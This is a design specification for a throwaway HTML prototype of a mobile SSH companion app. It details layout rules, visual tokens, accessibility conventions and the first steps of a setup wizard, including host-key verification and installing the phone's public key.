# Familiar for Mobile: interactive prototype specification

- Author: `proto-spec` (product designer); revision R1 by `spec-writer`. Date: 2026-12-21. Status: build spec for the
  throwaway HTML prototype, revised to the owner's decisions of 2026-12-21 03:12-04:15 +07:00.
- Binding brief: the owner's prototype brief. Decision source for revision R1: the owner's redesign brief §1-§24 and
  its later addenda (cited as "brief §n"; later sections override earlier ones; the brief wins over this file's older
  text and over what was built). Both briefs are working notes kept outside the repository; their decisions are
  recorded in `docs/plan/07-decisions.md`. App contract: `prototype/CONTRACT.md`
  (owned by `proto-shell`; where the two differ on a JS name, CONTRACT.md wins; on behaviour, this file wins).
- Sources: `docs/plan/05-stories.md` (US-nnn), the plan's UX aspect notes `ux.md` (UX-nn, SC-01..SC-43,
  N-01..N-05, flows), `aspects/ux-large-screens.md` (LS-nn, per-screen adaptive table §3, shortcuts §4),
  `aspects/rendering.md` §2 (file families), familiar-vscode `package.json`, `src/core/model.js`,
  `src/vscode/tooltips.js`, `src/vscode/views.js`, `docs/concepts.md`, `README.md` (bullet legend).
- The prototype shows plan behaviour with fake data. It never connects to anything. Where the plan puts a feature in a
  later milestone, the screen still exists and carries a milestone tag (`M1`, `M2`, `M3`, `Later`) in its header so
  the owner sees the full plan; the tag is shown in the layout control panel, never inside the device frame.

Contents: §0 conventions (§0.6 global design rules) · §A screen inventory · §B navigation map · §C session-management
parity · §D visual language · §E interaction scripts · §F fake data set · §G module ownership · §H coverage.

Revision R1 in one paragraph. There is **no bottom bar, no nav rail and no list pane**: the session list lives in a
**sidebar** (brief §1, §2). Home is one blended **Sessions** screen (SC-09); Inbox, Background, Archived and Projects are
no longer separate screens (SC-49, SC-50 and SC-10 are redirects). Onboarding is one **wizard** (SC-01..SC-08, brief §13,
§20). A session has no Chat / Terminal / Files tabs: **icon toggles in the app bar** switch views (brief §6, §7, §11).
Everything is **compact**, corners are **8 px** (R2), icons are **Material**, code uses the **VS Code palette**, parent
section headers are **sticky**, and there is **no nested scrolling** (brief §17, §19, §23). Needs-you is **yellow**
(DEC-165, parity batch B2 of 2026-12-23: the familiar-vscode status icon matrix replaced the orange of brief §14; §D.2). Bypass is offered per session (brief §9, §10). Session activity (tools and agents) is a new screen, SC-85
(brief §15). Where an older sentence below still says "tab", "Inbox", "rail", "bottom bar" or "yellow" for these, §0.6
and the screen entry that carries a "Brief §" citation win.

Revision R3 (owner feedback 2026-12-22, cited "OF1..OF4") adds four chat features: **OF1** the Bookmarks list (SC-86) reachable from a
session and globally, **OF2** the side question `/btw` (new SC-99), **OF3** a sticky prompt of the turn in view (SC-15), **OF4** real
Markdown tables with copy and a row cap (SC-15). Four follow-ups of the same day: **OF5** the Bookmarks control in the sidebar, rail and drawer plus a "Saved to Bookmarks" snackbar, **OF6** the version-drift
notice moves from the app-bar title into the more menu, **OF7** one Deny / Allow once button pair without icons on every action card, **OF8** Add folder
and Move in the session's more menu (new SC-12 mode `add`). Each is specified in its screen entry below; R3 wins over R1 and R2 where they differ.

Revision R2 (brief §25-§35, owner 04:20-05:05 and orchestrator decisions #50-#70) changes R1 as follows; **R2 wins over R1
wherever they differ**: corners are **8 px** (not 4 px) with **square list rows and square accent bars** (§26); the app bar is
**48 dp at every size, 40 dp at compact height** (§35 #66, #70); **no FABs**, "+" is a header icon button everywhere (§29);
every picker is a **centred popup modal** (`Fam.ui.picker`, §27); `/` is the **Command menu** (SC-22, §25 T1); SC-85 is the
**Agents panel** (§30); the composer has a **context ring**, **compaction**, a **vertical ⋮ inside its toolbar**, a taller
text area, **response actions** and **quote** (§25, §32); thirteen new screens **SC-86..SC-98** (§25, §30, §31); the sidebar
is either the **64 dp rail or the full 320 dp sidebar, never one inside the other** (§28 W1); **labels only from 840 dp**
(§33, #59); token and duration formats come from `Fam.format` (§35, #63); the "B" badge is the `layers` icon (§34, #61).

---

## 0. Conventions every module follows

### 0.1 Units and the device frame
- 1 dp = 1 CSS px inside the device frame. The frame has a width and height set by the layout panel; every layout rule
  below keys on the **frame** width class, never on the browser window (LS-01).
- Width classes: compact < 600, medium 600–839, expanded 840–1199, large ≥ 1200. Compact height < 480.
- Font scale 100 % / 130 % / 200 % multiplies every `--type-*` size token (§D.6); layouts reflow, nothing clips.

### 0.2 Pane model (from `ux-large-screens.md` §1)
- Brief §2, §6, §7, §21 replace the old L / D / S pane model with **sidebar**, **main** and **support pane**:
  - **Sidebar** = the session list (SC-09). It is the list: there is no separate list pane, no nav rail and no bottom
    navigation bar.
  - **Main** = the selected session (SC-15 / SC-16 / SC-17 as views of one session), or a project, computer or settings
    page opened from the sidebar.
  - **Support pane** (slot `support`) = Terminal, Files or Session activity beside the chat, 70 / 30.
- Sidebar by width class (brief §2, §12, §21):
  - **≥ 840 dp**: permanent, 320 dp (at 1280 dp it stays 320 dp), collapsible to a 64 dp **icon rail** (Ctrl+B). In book
    posture the sidebar width equals the hinge x: it fills the left screen and main fills the right (brief §5.5). **Rail
    versus sidebar (brief §28 W1)**: collapsed = the clean icon rail and nothing else (expand ≡, search, New session, Sessions
    with a needs-you badge, Computers, Settings); expanded = the full 320 dp sidebar; the rail is never rendered inside the
    sidebar or the sidebar squashed into the rail; the toggle, a reload and a resize keep the correct pairing.
  - **< 840 dp**: the home screen is the sidebar content at full width. Opening a session pushes it full screen and Back
    returns to the list. Inside a session an **edge swipe from the left** opens the same sidebar as a modal drawer
    (85 % width, max 360 dp, scrim; Esc, scrim or Back closes it). There is no ☰ in the app bar below 840 dp (brief
    §11 G3). New session is the "＋" icon button in the 48 dp header,
    right side (brief §29, decision #50): **there are no FABs anywhere**, `--fam-fab-clearance` is 0 and list bottoms get only
    normal padding.
  - Tabletop home (brief §34, which supersedes §2 and §5.6 here): the list sits in the lower half and the hero above; both
    panes end 24 dp above the fold; inside a session see SC-15.
- Alignment (brief §21 P2, §35 #66): the first bar of every pane is `--fam-appbar-h` = **48 dp at every window size**
  (the 48 / 52 / 56 scale is dropped; wizard and sheet-like full-screen heads use 48 dp too), **40 dp at compact height**
  (phone landscape, ≤ 480 dp tall; #70). Sidebar header row 1, session app bar and support-pane header share it and their
  bottom dividers sit on the same y. Toolbars are 36 dp; popup and sheet heads are 44 dp.
- Chrome budget (brief §12, §34 #60): fixed chrome above the list at most **48 dp on compact** and at most **84 dp in the
  sidebar**; one quiet banner line ≤ 40 dp directly under a bar is allowed. Session view: app bar 48 dp plus the composer,
  no other bars, and both **float** over the full-height transcript (owner requirement 2026-12-22, DEC-151: "Sticky versus
  floating" below), so neither reserves layout space.
- Sticky versus floating (brief §33, **amended by owner requirement 2026-12-22, DEC-151, US-176**): **sticky** = section headers,
  toolbars of lists, and (OF3) the pinned prompt of the turn in view inside the chat scroller; **floating** = in the session screen
  SC-15 the **header stack** (app bar, sub-bar, banner line) and the **dock** (the composer with its toolbar and status rows, the
  "Needs you" bar and queue), plus the scroll ↓ / ↑ buttons and snackbars. Everywhere else the app bar and toolbars stay in flow.
  - **Rules for a floating bar over a scroller (mandatory, owner requirement 2026-12-22; wording shared with familiar-vscode)**: the
    transcript runs the **full height** of the screen and nothing reserves its own band of layout space.
    - **R1** The transcript's bottom padding always equals the measured height of the whole bottom bar group (text box, toolbar, status
      rows, notices, cards, queue bar, "Needs you" bar), updated in the same frame as that group resizes, with no polling
      (`Fam.lib.chat.overlays.floatInsets`, a ResizeObserver). A view that is at the end stays at the end. (In the Compose build:
      the content padding follows the measured height; the keyboard inset is part of the screen's window, so the dock rides above it.)
    - **R2** The top padding equals the header height (app bar, sub-bar, banner line and their fade), so at the top the first line is
      fully below the header.
    - **R3** The transcript scrolls until its last line is fully above the bottom bars and its first line fully below the header, and no
      further. A further scroll at the end moves nothing; the only slack is the list padding plus the 12 dp fade. `scroll-padding`
      carries the same values, so scrollIntoView, Review and message search land clear of the bars; page keys scroll by the visible band.
    - **R4** Each bar is **opaque** (`--fam-float-alpha`, 100 % of `--fam-bg`; at 90 % the text behind the title could be read, DEC-190). The fade is a gradient strip at its free edge (`--fam-float-fade`, 12 dp),
      never a blur over the scrolling surface: **no `backdrop-filter` anywhere** (allowance measured at 0, check FL-8). It costs no extra
      frame time (measured, DEC-151). The fade belongs to the bar's box, so it counts in the padding and no line rests in it.
    - **R5** The bars take the pointer; the fade strips do not (touches pass to the transcript). No horizontal overflow, and the DOM does
      not grow: one wrapper element (`.sc15-top`) holds the app bar, sub-bar and banner line; the dock is the existing dock.
  - **Tabletop**: the transcript is the upper half (it ends 24 dp above the fold), the dock is the lower half; the dock overlaps
    nothing, so the bottom padding is 0 and no fade is drawn; the header still floats over the upper half.
  - **On-screen keyboard** (phone): the window shrinks (adjustResize); the dock rides on the window's bottom edge, above the keyboard.
    The control panel toggle "On-screen keyboard open (window shrinks)" (`Fam.device.setKeyboard`) simulates it (280 dp).
- Tabletop overlays: a dialog, picker or sheet sits in the lower half and starts at least 24 dp below the fold, like every control
  (`ui-overlay.js` `FOLD_CLEARANCE`; found by the fold-tabletop acceptance runs of the Command menu sheets, 2026-12-21).
- Support pane beside the chat only when both fit (brief §7.4): chat keeps ≥ 400 dp and the pane gets its minimum
  (Terminal 560 dp, Files 320 dp, Activity 320 dp), in practice Files from about 720 dp of main width and Terminal from
  about 960 dp. Otherwise the pane **replaces** the chat in main; it always does in book and tabletop postures.
  Collapsing the sidebar (Ctrl+B) re-evaluates.
- If the sidebar would hold fewer than 24 `0` glyphs of body text at the current font scale, collapse to one pane
  (LS-35).
- Transcript column and composer: max width 720 dp, centred in main, sharing left and right edges (brief §21 P3). Forms
  are capped at 720 dp, bottom sheets at 640 dp, dialogs at 560 dp, all centred. Buttons are never full width (LS-03): **a button is as wide as its label plus its padding** (owner rule 2026-12-22, DEC-163), see §0.6 "Buttons fit their text".
- Separating fold (book or flat foldable with hinge): the sidebar | main divider sits on the hinge; no control within the
  hinge bounds (LS-10). Tabletop: nothing interactive within 24 dp of the fold (P-18).
- Overlays by size (brief §13 I1, §27): **short action menus** (row ⋮, app-bar ⋮, composer ⋮, section ⋯) are anchored
  popovers at every size (`Fam.ui.menu`); a bottom sheet only when there is no anchor or the menu has more than 10 items
  on compact. **Pickers** (any choose-from-a-list surface: the mode picker, Command menu SC-22, model and effort SC-23,
  @file SC-21, switch project SC-76, move to group SC-78, output style SC-93) are **centred popup modals at every window
  size** through one helper, `Fam.ui.picker` (see §0.6). Content-heavy surfaces (plans, diffs, forms) stay bottom sheet on compact, dialog on medium and up, side sheet at
  expanded and up. Each SC below names its overlay form where it differs.

### 0.3 Standard state patterns (CAC-STATES, UX-75)
Every screen with remote data shows these. A screen entry lists only what differs, as `std` or a specific rule.

| Key | Pattern |
|---|---|
| empty | Icon (Material Symbol, 32 dp, `fg.muted`), one-line title, one-line reason collapsed behind "Why?" when longer than one line (brief §17 M1), one primary action. Two kinds: first use and no results ("No match for "…"" + Clear) |
| loading | Nothing for the first 300 ms, then a skeleton of 3–6 grey rows (no shimmer loop beyond 2 s, UX-85); never a bare spinner longer than the operation timeout. The chat has its own quiet state instead (§SC-15 Opening) |
| error | Inline panel: cause in one sentence + fix + **Retry** (and **Open Terminal** where a terminal fixes it). Cause words come from the SSH error catalogue (UX-86, §F.9) |
| offline | Cached content stays, read-only actions stay enabled, write actions are disabled with the reason on focus/hover; a stamp "Updated hh:mm" in the app bar subtitle |
| reconnecting | Same as offline plus the global connection banner SC-66 "Reconnecting to Studio · attempt 2 · Retry now" |
| stale | Content older than 60 s while connected but the feed lags: the stamp turns `--fam-warning` + text "Updated 3 min ago"; pull-to-refresh or **Refresh** |
| partial | Some computers answered, some not: content for the reachable ones + a "Not connected" section (US-100.1) |
| content | The normal view |

The layout panel has a **Force state** selector (`auto`, `empty`, `loading`, `error`, `offline`, `reconnecting`,
`stale`, `partial`) that every screen honours, so the owner can see each state on any screen.

### 0.4 Copy rules
- Nouns: Computer, Project, Session (UX-07). Never "host", "workspace" or "chat" as object names in UI text.
- Never "Claude", "Claude Code" or "Anthropic" in chrome, titles, icons or buttons. Plain-text "works with Claude Code"
  only in SC-01, SC-07 and SC-65 (About). The CLI is named "the `claude` command" in SC-07 rows only.
- Times: relative age in rows ("5m", "13h", "3d", same as `model.js` `age()`), full local stamp with offset in
  details and tooltips ("2026-12-21 14:02 +07:00", `localStamp()`).
- Mobile state words (US-017.2, DEC-68): In Visual Studio Code · Needs you · Working · Done · Stopped or failed ·
  Saved · Interrupted · Rewound. The extension's tooltip labels (`model.js:21-28`) appear only in the long-press
  details sheet's "In Familiar for Visual Studio Code" line (SC-19 Details), never as the row word.

### 0.5 Accessibility rules every module follows
- Every icon button has an `aria-label`; every session status icon has `role="img"`, an `aria-label` and a tooltip with the status word, the row's
  state word where it differs, the place and "forked" (§D.2, DEC-165).
- Row accessible name = `accessibleLabel()` pattern (`model.js:231-238`) with mobile words:
  "<title>, <state word>[, <status word> for an archived or chat-panel session], <process running | no process>, <place: in | below | outside the
  current project folder | parent folder of the current project>[, forked], <project>, <computer>, last active <n> <unit> ago".
- Focus ring: 2 dp `focus.ring` outline, 2 dp offset, ≥ 3:1. Initial focus is named per screen. Sheets trap focus and
  return it to the opener on close. Esc closes the top overlay and never approves (LS-24).
- No keyboard shortcut ever approves a card. Card buttons are reached by Tab and activated by Enter/Space only.
- `prefers-reduced-motion` or the panel's "Remove animations": spinners become a static `loading` glyph with the word
  "Working"; slide and fade durations go to 0.
- New chat messages are announced once in a polite live region; a new card is announced assertively once.

### 0.6 Global design rules (revision R1; every screen inherits them)

**Compact density (brief §17 M1, §11 G2).** The prototype shows Compact only; a screen entry lists only what differs. The app also
has a Normal density, its default (DEC-240, 2026-12-25); its values are in `docs/design/ui-standard.md`.
| Element | Value |
|---|---|
| Body / secondary text | 14 / 12.5 px, line-height 1.35; chat body 14 px, assistant text line-height 1.5 (brief §24 S5) |
| Card, sheet, dialog | padding 12 px (8 px vertical inside lists), 1 px neutral border, no shadows on compact |
| Gaps | 8 px between blocks, 12 px between sections; spacing on a 4 px grid (4, 8, 12, 16, 24) |
| App bar height | **48 dp at every size, 40 dp at compact height** (`--fam-appbar-h`; brief §35 #66, #70, which drop the 48 / 52 / 56 scale); toolbars 36 dp; popup and sheet heads 44 dp |
| Icon button | one ghost size per density: 32 dp visual, icon 16 px in rows and menus and 20 px in bars, hit area 48 dp on touch and 40 dp with a pointer; ghost: no border and no fill at rest (brief §21 P1, §33) |
| Buttons | **fit their text** (width = label + padding, never stretched to the row, dialog or sheet; DEC-163); 32 dp visual, hit 48 dp; primary = filled accent, secondary = text only; chips (mode, model, agents) = 28 dp ghost text + icon, no fill, no border; no bordered icon boxes anywhere |
| Text input | 36 dp single line; the placeholder is the label |
| List / option row | one-line list rows use `--fam-row-1` = **36 dp**; menu and picker rows 32 dp with a pointer and 40 dp on touch (hit area stays 44-48 dp); two-line session rows keep their height (60 dp, 76 dp for three lines; 52 / 68 dp from 840 dp); anything else is an outlier (brief §35 #67). Session and search-hit **list rows are square** (radius 0), see below |
| Radio / checkbox | 16 px glyph |
| Headings inside cards | none when the content says it (the question is the title); no decorative chips or badges |

- **Radius is 8 px** (brief §26, owner 04:33 "rounding ubah ke 8px aja deh"; overrides §19 O1's 4 px): every
  `--fam-radius-*` token and `--chat02-radius` is 8 px; the switch thumb is 6 px; the only other exception is `50%` for state
  dots and avatars of 8 px or less. Never hard-code a radius. Rounded corners stay on **boxes** (cards, composer, popovers,
  popups, chips, buttons, bubbles). **Session list rows and search-hit rows are square** (`border-radius: 0`, selected or not;
  owner 04:38). An **accent bar on the start edge** (selected session row, search hit, notification card channel bar,
  transcript quote and error, Markdown quote) keeps square start corners. (Replaces the 4 / 8 / 16 / 999 scale and R1's 4 px.)
- **Icons are Material** (brief §23 R4): UI icons are Material Symbols (Outlined, weight 400, Apache-2.0) and file and
  folder icons are the Material Icon Theme (MIT). Every menu item, settings row, option row and text action in a sheet or
  dialog has a leading icon, 16 px in menus and rows, 20 px in toolbars, so the icon column lines up (brief §22 Q;
  smoke gate MENU-ICON). One central map, `Fam.icons.forAction(idOrLabel)`, gives the same icon for the same action
  everywhere (map in §D.4). No sparkle, star or asterisk shape, and `auto_awesome` is forbidden.
- **Labels (brief §11 G1, §33, §34 decision #59)**: **labels only from 840 dp; values show when they fit.** Below 840 dp a
  control shows an icon only when the icon carries the meaning; tooltip and accessible name carry the word. Words stay for
  the session title and destructive confirm buttons. Values (counts, "62%", times, "Opus 5.5 · Extra high") are data and
  show whenever they fit; the mode name and the word "agents" are labels (from 840 dp). From 840 dp labels may appear beside
  icons (New session, Review, mode word, Computers, Settings). Every ⋮ has the accessible name "More actions" (#68).
- **Pickers (brief §27)**: `Fam.ui.picker` is the one helper for any choose-from-a-list surface: a **centred popup modal at
  every window size** with a scrim, width min(100 % − 32 px, 400 px) (520 px for the Command menu and the Agents panel),
  max height min(70 %, 560 px), 8 px corners, an optional filter field pinned on top, **the list is the only scroller**. Rows
  are ONE line of 32 dp (40 dp on touch): icon 16 · label · muted hint on the same line, ellipsized · right side: a check
  icon for the current choice (no radio circles), a value, a switch or ›. No two-line descriptions and no tag boxes (a source
  such as "Built-in" is muted text at most); the full description is the tooltip and accessible description.
- **Controls (brief §28 W3)**: no native-looking `<select>` or large checkbox in content UI. `Fam.ui.select` is a compact
  ghost dropdown button (label + chevron, 28 dp, 32 dp on touch) opening the compact menu with a check on the current value;
  `checkboxRow` is 32 dp with body-size text. A viewer toolbar is ONE 36 dp row; statistics and read-only notes go into one
  quiet muted status line at the bottom (VS Code status-bar style), never stacked lines above the content.
- **Number formats (brief §35 decision #63, `Fam.format` in `js/core/kernel.js`)**: `tokens(n)` = integer below 1,000, then one
  decimal in k, then M ("893", "124.0k", "1.2M", never "1000.0k"; null, NaN and negatives read 0); `duration(ms)` = "18s"
  below a minute, "59m 59s" below an hour, "3h 0m" from an hour, "3d 4h" from a day (whole seconds, floored); option
  `precise` shows one decimal below 10 s ("2.1s", tool timings), option `compact` drops zero seconds ("2m"); `bytes` = B /
  KiB / MiB / GiB; `age` = "just now", "n min ago", "n h ago", "yesterday", "n d ago"; `time` = hh:mm and `dateTime` =
  yyyy-mm-dd hh:mm in the configured zone. Every screen formats through these.
- **One place for "+" (brief §29)**: New session and Add computer are icon buttons in the top header; no FAB exists and
  `Fam.ui.fab` is not used.
- **Menus (brief §13 I1)** use one primitive, `Fam.ui.menu`: an anchored popover, no title bar, no ×, Esc / outside tap /
  Back closes it; rows 40 dp on touch and 32 dp with a pointer (brief §35 #67), 12 dp horizontal padding; icon gutter shown only if at
  least one item has an icon (Q requires one, so it is always shown); max width 280 dp, max height 70 % of the window with
  the menu as its only scroller; separators 1 px with 4 dp margin; a choice of 2-3 options is one inline segmented row, a
  boolean is a switch row, a checkmark marks the current single choice; frequent items first, destructive last in danger
  colour after a rule.
- **Banners (brief §19 O2, §34 #60: one quiet line ≤ 40 dp under a bar is allowed)**: `Fam.ui.banner` and `Fam.lib.system.banner` render ONE line of 32 dp: a coloured 16 px icon,
  12.5 px regular text with an ellipsis, at most one text action, × when dismissible; neutral surface with a 1 px bottom
  border, no left bar, no tint. Tapping the text expands up to 2 more lines. At most ONE banner per pane: the most
  important one; the rest collapse into a "+N" chip on it that cycles through them. Every "banner" below follows this.
- **Scrolling (brief §11 G5, §23 R2)**:
  - Every screen is: the app bar (fixed) → at most one fixed sub-bar of ≤ 36 dp (the sidebar search row, the Explorer git
    line, a file view's find bar) → ONE content scroller. (Brief §23 R2 lists the git line both as a fixed sub-bar and
    as sticky; either way it stays pinned above the tree. N1's "inside the scroller" is superseded.) Exactly one vertical scroller per pane or sheet;
    never a vertical scroller inside another one. Horizontal scroll inside a vertical one is allowed (code blocks, wide
    tables, chip rows). Overlays are their own layer and may scroll.
  - Inside the content scroller every **parent section header is sticky** (`position: sticky; top: 0`, pane background,
    1 px bottom divider): session sections and project groups, the Explorer git line, open tree folders (the open
    folder's row stays pinned while its children scroll, at most 3 levels), Settings groups, SC-85 sections, the
    "Titles | Messages" switch. Only content rows scroll. (Overrides brief §12's "section headers scroll with the list".)
  - Consistency rule (brief §33): the same thing sits in the same place on every screen (back and title left, actions
    right in a fixed order: primary, view toggles, ⋮ last); colours, font sizes and weights come from tokens only; one
    start inset per pane, icons and bullets on one vertical axis, baselines aligned in rows.
  - Scrollbars are hidden everywhere inside the device frame (`scrollbar-width: none`, `::-webkit-scrollbar { display:
    none }`); the control panel keeps its own.
- **Tap-top (brief §11 G6)**: a tap on the status bar, on an empty part of the app bar or on its title scrolls the active
  pane's scroller to the top (smooth; instant under reduced motion) on every vertical list or page except the chat. In
  the chat each tap scrolls to the start of the previous turn (the previous user message above the viewport); repeated
  taps keep stepping up; at the oldest loaded turn the next tap loads earlier items.
- **Code palette (brief §23 R3)**: every highlighter (chat code blocks, file viewers, editors, diffs) uses only the
  `--fam-code-*` tokens in §D.1, taken from the VS Code default themes (MIT).
- **Buttons fit their text (owner rule 2026-12-22, DEC-163; checks PB-19..PB-22)**: every button, in cards (the decision pair, question, plan, trust and setup cards), the digest rows, sheets, dialogs, empty states, banners, the queue actions
  (**Send now**, **Edit**, **Remove**) and settings, takes the width of its label (and icon) plus its padding: `width: fit-content`, never `flex: 1`, never `width: 100%`, and no equal width inside a pair. The touch target stays 48 dp through
  the padding or the invisible hit extension (32 dp visual, 48 dp hit; 48 dp minimum width for an icon-only button). A group is aligned left or right by the rule of its own place (cards, sheets and dialogs: right; empty states: centred;
  the digest and queue rows: left), with one 8 px gap, and **wraps to a second row** on a narrow width or at 200 % font instead of shrinking a button below its label. **Exceptions that stay full width** (a row that is itself the tap target, not a button):
  a list row (session, file, picker, digest option or line, setting row, group header), the composer's text field, and the sheet/dialog bodies. A primary action in a bottom sheet on a compact phone is **not** an exception: no SPEC rule defines
  a full-width one, so it fits its text too.
- **Decision pair (owner feedback 2026-12-22, OF7)**: every card that asks for a decision ends in ONE shared component, `cards.decisionPair(secondary, primary)` The 32 dp / 48 dp hit rule holds on the card screens SC-24 and SC-27 too (the card tokens are declared on `.fam-decision`, not only on `.fam-card`); check C-024-T1.
  (chat-03): Deny / Allow once (SC-24), Cancel / Deny (its reason form), Skip / Submit (SC-26), Keep planning / Approve and Cancel / Send (SC-27),
  Cancel / Always allow (SC-25). The two buttons are **text only, with no icon** (the auto-icon map has no entry for allow, allow once, approve, deny or
  reject, and the pair opts out of the dialog auto-icon), identical in height, font size, weight, line height and radius, **each as wide as its own label plus padding (no equal width; DEC-163)**,
  right-aligned with an 8 px gap, wrapping to a second row on a narrow width (or a large font) rather than shrinking below the label; only the variant differs (outline for the secondary, filled for the primary, danger for a destructive primary). The terminal
  prompt lists its options as plain numbered text and echoes the answer without a check or cross glyph. A single-action card ("Open Terminal") is not a pair. **This differs on purpose from familiar-vscode, whose approval prompt is a list of numbered choices; mobile is a two-button pair plus a More menu (PARITY D-20).**
- **Cards** (SC-24, SC-26, SC-27, SC-28) follow brief §17 M2: one-line header with the type icon (input yellow for needs-you, DEC-165), no
  computer or project chip inside the session view, no "Screenshots blocked" chip, 36 dp option rows, 1 px neutral border;
  a failed card uses a red left icon only; no red or orange borders, no tints.
- **Confirmations (brief §10)**: switching to Edit automatically, Auto or Bypass takes one confirmation and no biometric;
  Default and Plan take none; every approval card keeps the biometric.

---

## A. Screen inventory

Format per entry: **ID · Name · type · milestone · owner module** · Purpose · Stories · Entry points · Layout
(C = compact, M = medium, E = expanded, L = large; P = postures: CH compact height, TT tabletop, BK book) · States ·
Keyboard and focus · Copy (key strings). `std` = §0.3 pattern. Types: S screen, Sh sheet or dialog, Ov overlay,
N notification surface, Sys simulated system surface.

### A.1 Onboarding and computers

**The "Set up Familiar" wizard (brief §13 I4, §20) — SC-01..SC-08 are the steps of ONE wizard, not separate screens.**
Step order (brief §20 overrides the I4 numbering, because the host key is pinned before any credential is used, DEC-09):

| Step | Name | Content | Built from |
|---|---|---|---|
| 1 | Hello | what is needed, "Add a computer" | SC-01 |
| 2 | Your computer | the add form, plus import from ssh config | SC-02, SC-03 |
| 3 | Say hi | host key check; changed key | SC-05, SC-06 |
| 4 | Key | this phone's key | SC-04 |
| 5 | Check-up | prerequisites checklist | SC-07 |
| 6 | Approvals on your phone | hook consent | SC-08 |
| 7 | Done | a ready list, confetti | wizard frame |

- **Frame**: a 48 dp header with ← (or ×), progress dots `●●●○○○○` that fill with the accent as you go (accessible text
  "Step 3 of 7") and **Skip** only where a step is optional. The body is ONE scroller; the primary action is pinned at
  the bottom: one primary action per step plus at most one secondary text button.
- **Brevity rule**: at most 2 short sentences per step; details sit behind "Why?" which expands inline; at least 60 % of
  the first viewport is the step's real task.
- **Fun guide**: the Familiar mark (our own cat-like activity icon, `media/activity.svg`) speaks in a small speech
  bubble with one friendly line per step, e.g. "Hi! I'll help you reach your computer from here." and "Nice, your
  computer says hi back." Small celebrations: an animated check per completed step, a gentle mark wiggle on success, a
  light confetti burst of at most 24 CSS particles on Done. All motion is off under reduced motion. No Claude,
  Claude Code or Anthropic marks; no spark or asterisk shapes.
- **Security stays serious**: the host-key fingerprint (SC-05), an identity change (SC-06) and the hook consent (SC-08)
  keep their exact security wording and need explicit confirmation. No jokes in warnings; on those steps the guide bubble
  switches to a calm, serious line.
- **Seed**: "Start as new user" in the panel starts the wizard at step 1; every step is reachable (IS-07 covers the
  path). SC-13 (trust a folder) stays contextual and uses the same frame when opened later.

**SC-01 · Hello (welcome and requirements) · S · M1 · proto-system**
- Brief §13 I4, §20. Wizard step 1 of 7.
- Purpose: tell a first-time user what is needed before adding a computer. Stories: US-010, US-110 (M3 help link).
- Entry: first launch (no computers saved); Computers → overflow → "Setup guide".
- Layout: the wizard frame; C full screen, primary button pinned at the bottom; M centred card capped 560; E/L centred
  card capped 560 (no two-column layout: the progress is the header dots); CH the body scrolls, button stays pinned.
- States: content only (no remote data).
- Keyboard: initial focus on the heading; Enter = **Add a computer**.
- Copy: guide bubble "Hi! I'll help you reach your computer from here."; title "Prompt your computer from your
  phone"; one line "You need a computer you can reach with SSH, with the `claude` command signed in." and a "Why?"
  link that expands: "A computer you can reach with SSH (home network or Tailscale)", "The `claude` command installed and
  signed in on that computer (works with Claude Code)", "About 5 minutes". Buttons: **Add a computer** (primary),
  **Setup guide** (text, M3, opens a local help page in-frame).

**SC-02 · Add computer · S · M1 · proto-system**
- Brief §13 I4, §20. Wizard step 2 of 7 ("Your computer"). Guide line e.g. "Where is your computer?".
- Purpose: manual form. Stories: US-001, US-008 (M2 several addresses), US-002 entry.
- Entry: SC-01; SC-37 "＋" (opens the same frame outside the wizard progress); SC-38 Edit.
- Layout: the wizard frame, one scroller, **Save** pinned at the bottom; C full-screen form; M form capped 560 centred;
  E/L the same capped card in main; CH single column scroll. Inputs are 36 dp with the placeholder as the label; "+ Add
  another address", Accent and Import sit under one "More options" row when there is room for only the required fields.
- Fields (in focus order): Name (optional) · Address (required) · Port (placeholder 22) · User (required) ·
  "+ Add another address" (M2, no limit, DEC-150) · Accent (4 swatches, auto-picked) · **Import from ssh_config** (M2,
  opens SC-03) · **Save** (primary, disabled until address and user valid).
- Validation (live, on blur and on Save): port 1–65535 ("Port must be 1 to 65535"); address refuses spaces, a scheme
  or a path ("Enter only the computer's name or IP address"); `100.64.0.0/10` shows hint "Tailscale address"; duplicate
  name case-insensitive ("Name already used"); empty name → address becomes the name; name up to 100 characters and user up to 255 (the store's CHECKs, technical safeguards, DEC-150: the message says "the longest the app can store", nothing is cut); any number of addresses.
- States: content; error (field errors inline, `aria-describedby`); no remote states (local form).
- Keyboard: initial focus Name; Enter in the last field submits.

**SC-03 · Import from ssh_config · Sh · M2 · proto-system**
- Purpose: pick `Host` entries. Stories: US-002.
- Entry: SC-02 "Import from ssh_config" → simulated system file picker (SC-79 in "open" mode) → this sheet.
- Brief §13 I4. Part of wizard step 2; opens over the frame.
- Layout: C bottom sheet; M dialog ≤ 560; E/L side sheet; CH full-screen sheet. One scroller (the list).
- Content: checklist rows "studio · studio.home.arpa · dev · 22" with "Ignored: IdentityFile, ProxyJump" under rows
  that had them; wildcard `Host *` not listed; **Import (n)** primary, **Cancel**.
- States: empty "No entries found" (0-byte or binary file); error "File too large (over 256 KiB)"; content.
- Keyboard: Space toggles a row; Ctrl+A selects all; Esc cancels.

**SC-04 · Set up access (this phone's key) · S · M1 · proto-system**
- Purpose: create the phone key and get it onto the computer. Stories: US-003, US-005.
- Brief §13 I4, §20. Wizard step 4 of 7 ("Key"), after the host key is trusted at step 3.
- Entry: after SC-05 trust, when the key is not yet accepted; SC-38 "This phone's key".
- Layout: the wizard frame, one scroller, primary action pinned; C full screen; M capped; E/L capped card in main. The
  two paths are two 36 dp option rows (radio), not stacked cards; the unused path's detail is behind "Why?".
- Content: key block (monospace, wraps, never truncates): `ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIFAKEFAKEFAKE…
  familiar@Pixel-Fold 2026-12-21` (fake, clearly marked "example" in data). Two paths as radio cards:
  1. **Install with password once** (shown when the fake computer allows passwords): password field (masked, never
     stored; copy "Used once to add this phone's key, then forgotten"), **Install key**.
  2. **Copy the command** → shows `mkdir -p ~/.ssh && echo 'restrict,pty ssh-ed25519 … familiar@Pixel-Fold
     2026-12-21' >> ~/.ssh/authorized_keys`, **Copy**, **Share**, then **I ran it, connect**.
- States: loading "Creating this phone's key…" (≤ 1 s simulated); error "Password not accepted" (wrong password
  `wrong` in the fake); error "Password sign-in is turned off on this computer. Use the command instead." ; content.
- Keyboard: initial focus on the key block; Ctrl+C copies the focused key block.

**SC-05 · Verify computer (first-use fingerprint) · Sh · M1 · proto-system**
- Purpose: trust on first use. Stories: US-004.
- Brief §13 I4, §20. Wizard step 3 of 7 ("Say hi"). Security wording is exact; the guide bubble is serious here.
- Entry: first connect of a new computer. Cancelling changes the connection only while the key is not trusted yet.
